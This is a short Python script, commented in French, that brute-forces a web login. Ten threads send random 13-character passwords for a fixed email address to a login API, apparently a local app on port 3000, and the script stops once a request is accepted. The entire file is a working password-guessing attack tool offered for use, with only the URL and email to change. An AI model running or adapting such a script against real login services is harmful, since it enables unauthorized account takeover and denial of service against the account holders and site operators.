import requests
import string
import secrets
import threading
from concurrent.futures import ThreadPoolExecutor
import time

chars = string.ascii_letters + string.digits + '! '
lengths = [13]
url = "http://localhost:3000/api/auth/login"
email = "tea@gmail.com"
max_workers = 10  # moins de threads
max_attempts = 100000000

found = threading.Event()
attempt_count = 0
attempt_lock = threading.Lock()

session = requests.Session()  # session réutilisable

def generate_random_password(length):
    return ''.join(secrets.choice(chars) for _ in range(length))

def try_password():
    global attempt_count
    while not found.is_set():
        password = generate_random_password(secrets.choice(lengths))
        payload = {
            "email": email,
            "password": password
        }
        try:
            response = session.post(url, json=payload)
            with attempt_lock:
                attempt_count += 1
                print(f"[{attempt_count}] [{response.status_code}] {email}:{password} => {response.text}")

            if 200 <= response.status_code < 400:
                print(f"##### Mot de passe : {password}")
                found.set()

            response.close()  # libérer la connexion

        except Exception as e:
            print(f"❌ Erreur : {e}")

        time.sleep(0.01)

def main():
    start = time.time()
    with ThreadPoolExecutor(max_workers=max_workers) as executor:
        for _ in range(max_workers):
            executor.submit(try_password)
    print(f"Essais effectués : {attempt_count}")

if __name__ == "__main__":
    main()
